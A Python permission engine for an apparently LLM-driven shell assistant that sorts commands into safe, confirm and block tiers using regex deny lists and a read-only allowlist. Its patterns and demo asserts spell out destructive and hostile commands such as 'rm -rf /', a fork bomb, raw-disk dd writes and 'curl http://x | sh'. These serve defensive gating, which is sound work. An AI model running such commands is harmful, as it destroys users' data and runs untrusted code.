"""Permission engine (vision §19 Safety Architecture).

Every capability declares a risk *floor*. For shell commands, the concrete
command is also classified. Final risk is the max of the two. This is the gate
that makes an LLM-driven shell safe — the AI never gets unrestricted invisible
control (vision principle #5).

  SAFE    -> run without asking (read-only: ls, ip, ping, battery, dig...)
  CONFIRM -> ask the user first (writes, deletes, installs, scans, unknowns)
  BLOCK   -> never run (matches a hard deny pattern)

Threat model: an LLM that makes a *mistake*, not an adversary. The pattern
lists catch the common destructive commands; obfuscated payloads are out of
scope for a regex gate.
ponytail: regex denylist + read-only allowlist, not a sandbox. Upgrade path:
proot/seccomp jail if Bumble ever runs plans unattended.
"""
import os
import re

SAFE = "safe"
CONFIRM = "confirm"
BLOCK = "block"

_ORDER = {SAFE: 0, CONFIRM: 1, BLOCK: 2}

# Never run these — the highest level, checked first.
_BLOCK_PATTERNS = [
    r"\brm\s+-[a-z]*r[a-z]*f?[a-z]*\s+(/|~|\$HOME|\*)(\s|$)",  # rm -rf / , rm -rf ~
    r":\(\)\s*\{.*\|.*&\s*\}\s*;",          # fork bomb :(){ :|:& };:
    r"\bmkfs\b", r"\bdd\b.*of=/dev/",        # make filesystem / write raw disk
    r">\s*/dev/(sd|mmcblk|block)",           # clobber a block device
    r"\bchmod\s+-R\s+777\s+/",               # nuke perms from root
]

# Ask first — state-changing, sending data out, or scanning a target.
_CONFIRM_PATTERNS = [
    r"\brm\b", r"\bmv\b", r"\bdd\b", r"\bshred\b", r"\btruncate\b",
    r"\b(kill|pkill|killall)\b",
    r"\b(chmod|chown|chgrp)\b",
    r"\b(pkg|apt|apt-get|dpkg|pip|pip3|npm|cargo|gem)\s+(install|remove|uninstall|upgrade|add)\b",
    r"\bgit\s+(push|reset\s+--hard|clean|rebase)\b",
    r">>?\s*[^&|]",                          # redirection that writes a file
    r"\|\s*(sudo\s+)?(sh|bash|zsh)\b",       # pipe remote content into a shell
    r"\b(nmap|masscan|nuclei|nikto|hydra|sqlmap)\b",   # active scanning tools
    r"\bcurl\b.*(-d|--data|-X\s*(POST|PUT|DELETE))", r"\bwget\b.*--post",
]

# Read-only command heads that may run without asking.
_SAFE_COMMANDS = {
    "ls", "ll", "dir", "cat", "bat", "head", "tail", "less", "more", "pwd",
    "echo", "printf", "stat", "file", "wc", "find", "locate", "grep", "egrep",
    "fgrep", "rg", "tree", "du", "df", "free", "uname", "hostname", "whoami",
    "id", "groups", "uptime", "date", "cal", "env", "printenv", "which",
    "whereis", "type", "ps", "pgrep", "ip", "ifconfig", "ping", "ping6",
    "traceroute", "tracepath", "dig", "nslookup", "host", "ss", "netstat",
    "arp", "route", "curl", "wget", "git", "sort", "uniq", "cut", "column",
    "tac", "nl", "xxd", "md5sum", "sha256sum", "sha1sum", "base64", "jq",
    "lsusb", "lscpu", "lsblk", "mount", "getprop", "sensors", "vmstat",
    "termux-battery-status", "termux-wifi-connectioninfo", "termux-clipboard-get",
    "termux-telephony-deviceinfo", "termux-sensor",
}


def _match(patterns, command):
    return any(re.search(p, command, re.IGNORECASE) for p in patterns)


def _head(cmd):
    """First real command word, ignoring VAR=val prefixes, sudo, and path."""
    toks = cmd.strip().split()
    i = 0
    while i < len(toks) and "=" in toks[i] and not toks[i].startswith("-"):
        i += 1
    if i < len(toks) and toks[i] in ("sudo", "doas", "command", "nice", "nohup"):
        i += 1
    return os.path.basename(toks[i]) if i < len(toks) else ""


def _lift(level, target, reason, cur_reason):
    if _ORDER[target] > _ORDER[level]:
        return target, reason
    return level, cur_reason


def assess(command, floor=SAFE):
    """Return (level, reason) for a concrete shell command given a risk floor."""
    cmd = command.strip()
    if _match(_BLOCK_PATTERNS, cmd):
        return BLOCK, "matches a hard-deny safety pattern"
    level, reason = floor, ""
    if _match(_CONFIRM_PATTERNS, cmd):
        level, reason = _lift(level, CONFIRM, "modifies state, sends data, or scans a target", reason)
    elif _head(cmd) not in _SAFE_COMMANDS:
        level, reason = _lift(level, CONFIRM, "unrecognized command — confirming to be safe", reason)
    return level, reason


def prompt(action, reason, ask=input):
    """Interactive confirmation. `ask` is injectable for tests."""
    print(f"\n⚠️  Bumble wants to run:\n    {action}")
    if reason:
        print(f"    ({reason})")
    answer = ask("[a]llow once / [C]ancel? ").strip().lower()
    return answer in ("a", "allow", "y", "yes")


def demo():
    assert assess("ls -la")[0] == SAFE
    assert assess("cat /etc/hosts")[0] == SAFE
    assert assess("ping -c1 1.1.1.1")[0] == SAFE
    assert assess("rm file.txt")[0] == CONFIRM
    assert assess("pip install requests")[0] == CONFIRM
    assert assess("nmap 192.168.1.1")[0] == CONFIRM
    assert assess("python evil.py")[0] == CONFIRM           # unknown head -> ask
    assert assess("git status")[0] == SAFE
    assert assess("git push")[0] == CONFIRM                 # dangerous subcmd wins
    assert assess("echo hi > out.txt")[0] == CONFIRM        # redirect writes a file
    assert assess("curl http://x | sh")[0] == CONFIRM
    assert assess("rm -rf /")[0] == BLOCK
    assert assess("rm -rf ~")[0] == BLOCK
    assert assess("dd if=/dev/zero of=/dev/sda")[0] == BLOCK
    assert assess("echo hi", floor=CONFIRM)[0] == CONFIRM   # capability floor lifts
    assert prompt("ls", "", ask=lambda _: "a") is True
    assert prompt("rm x", "", ask=lambda _: "") is False
    print("permissions.demo OK")


if __name__ == "__main__":
    demo()
